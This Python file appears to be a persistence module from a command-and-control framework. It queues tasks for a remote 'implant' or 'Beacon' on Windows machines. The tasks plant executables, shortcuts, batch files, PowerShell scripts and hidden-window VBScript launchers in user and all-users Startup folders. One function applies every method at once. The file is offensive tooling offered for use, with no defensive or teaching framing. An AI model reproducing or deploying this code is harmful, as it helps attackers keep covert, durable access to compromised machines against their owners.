"""
Startup Persistence — Startup folder-based persistence
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class StartupPersistence:
    """
    Startup folder persistence module
    
    Methods:
    - User startup folder
    - All users startup folder
    - Common startup folder
    - Startup folder for specific user
    - Shortcut creation
    - Batch file creation
    """
    
    # Startup folder paths
    USER_STARTUP = "C:\\Users\\%USERNAME%\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"
    ALL_USERS_STARTUP = "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp"
    SYSTEM_STARTUP = "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"
    
    @staticmethod
    def copy_to_user_startup(implant_id: str, source_path: str, target_name: str = "") -> Optional[int]:
        """
        Copy file to user startup folder
        
        Args:
            implant_id: Beacon ID
            source_path: Source file path
            target_name: Target name (optional)
            
        Returns:
            Task ID or None
        """
        if not target_name:
            target_name = os.path.basename(source_path)
        
        return manager.add_task(
            implant_id,
            f'copy "{source_path}" "{StartupPersistence.USER_STARTUP}\\{target_name}"'
        )
    
    @staticmethod
    def copy_to_all_users_startup(implant_id: str, source_path: str, target_name: str = "") -> Optional[int]:
        """
        Copy file to all users startup folder
        
        Args:
            implant_id: Beacon ID
            source_path: Source file path
            target_name: Target name (optional)
            
        Returns:
            Task ID or None
        """
        if not target_name:
            target_name = os.path.basename(source_path)
        
        return manager.add_task(
            implant_id,
            f'copy "{source_path}" "{StartupPersistence.ALL_USERS_STARTUP}\\{target_name}"'
        )
    
    @staticmethod
    def create_shortcut(implant_id: str, target: str, shortcut_name: str,
                        user_startup: bool = True) -> Optional[int]:
        """
        Create shortcut in startup folder
        
        Args:
            implant_id: Beacon ID
            target: Target executable
            shortcut_name: Shortcut name
            user_startup: Use user startup instead of all users
            
        Returns:
            Task ID or None
        """
        startup_path = StartupPersistence.USER_STARTUP if user_startup else StartupPersistence.ALL_USERS_STARTUP
        shortcut_path = f"{startup_path}\\{shortcut_name}.lnk"
        
        return manager.add_task(
            implant_id,
            f'powershell -command "$ws = New-Object -ComObject WScript.Shell; $s = $ws.CreateShortcut(\'{shortcut_path}\'); $s.TargetPath = \'{target}\'; $s.Save()"'
        )
    
    @staticmethod
    def create_batch(implant_id: str, command: str, batch_name: str,
                     user_startup: bool = True) -> Optional[int]:
        """
        Create batch file in startup folder
        
        Args:
            implant_id: Beacon ID
            command: Command to execute
            batch_name: Batch file name
            user_startup: Use user startup instead of all users
            
        Returns:
            Task ID or None
        """
        startup_path = StartupPersistence.USER_STARTUP if user_startup else StartupPersistence.ALL_USERS_STARTUP
        batch_path = f"{startup_path}\\{batch_name}.bat"
        
        return manager.add_task(
            implant_id,
            f'echo {command} > "{batch_path}"'
        )
    
    @staticmethod
    def create_vbs(implant_id: str, command: str, vbs_name: str,
                   user_startup: bool = True) -> Optional[int]:
        """
        Create VBScript in startup folder
        
        Args:
            implant_id: Beacon ID
            command: Command to execute
            vbs_name: VBScript file name
            user_startup: Use user startup instead of all users
            
        Returns:
            Task ID or None
        """
        startup_path = StartupPersistence.USER_STARTUP if user_startup else StartupPersistence.ALL_USERS_STARTUP
        vbs_path = f"{startup_path}\\{vbs_name}.vbs"
        
        script = f'''
Set WshShell = CreateObject("WScript.Shell")
WshShell.Run "{command}", 0, False
'''
        return manager.add_task(
            implant_id,
            f'echo "{script}" > "{vbs_path}"'
        )
    
    @staticmethod
    def create_ps1(implant_id: str, command: str, ps1_name: str,
                   user_startup: bool = True) -> Optional[int]:
        """
        Create PowerShell script in startup folder
        
        Args:
            implant_id: Beacon ID
            command: Command to execute
            ps1_name: PowerShell file name
            user_startup: Use user startup instead of all users
            
        Returns:
            Task ID or None
        """
        startup_path = StartupPersistence.USER_STARTUP if user_startup else StartupPersistence.ALL_USERS_STARTUP
        ps1_path = f"{startup_path}\\{ps1_name}.ps1"
        
        return manager.add_task(
            implant_id,
            f'echo "{command}" > "{ps1_path}"'
        )
    
    @staticmethod
    def delete_from_startup(implant_id: str, filename: str, user_startup: bool = True) -> Optional[int]:
        """
        Delete file from startup folder
        
        Args:
            implant_id: Beacon ID
            filename: File name
            user_startup: Use user startup instead of all users
            
        Returns:
            Task ID or None
        """
        startup_path = StartupPersistence.USER_STARTUP if user_startup else StartupPersistence.ALL_USERS_STARTUP
        return manager.add_task(
            implant_id,
            f'del "{startup_path}\\{filename}"'
        )
    
    @staticmethod
    def list_startup(implant_id: str, user_startup: bool = True) -> Optional[int]:
        """
        List startup folder contents
        
        Args:
            implant_id: Beacon ID
            user_startup: Use user startup instead of all users
            
        Returns:
            Task ID or None
        """
        startup_path = StartupPersistence.USER_STARTUP if user_startup else StartupPersistence.ALL_USERS_STARTUP
        return manager.add_task(
            implant_id,
            f'dir "{startup_path}"'
        )
    
    @staticmethod
    def create_all_persistence(implant_id: str, name: str, path: str) -> Dict[str, Optional[int]]:
        """
        Create all startup persistence methods
        
        Args:
            implant_id: Beacon ID
            name: Name base
            path: Executable path
            
        Returns:
            Dictionary of task IDs
        """
        results = {}
        results["copy_user"] = StartupPersistence.copy_to_user_startup(implant_id, path, f"{name}.exe")
        results["copy_all"] = StartupPersistence.copy_to_all_users_startup(implant_id, path, f"{name}.exe")
        results["shortcut"] = StartupPersistence.create_shortcut(implant_id, path, name)
        results["shortcut_all"] = StartupPersistence.create_shortcut(implant_id, path, f"{name}_all", user_startup=False)
        results["batch"] = StartupPersistence.create_batch(implant_id, path, name)
        results["vbs"] = StartupPersistence.create_vbs(implant_id, path, name)
        return results
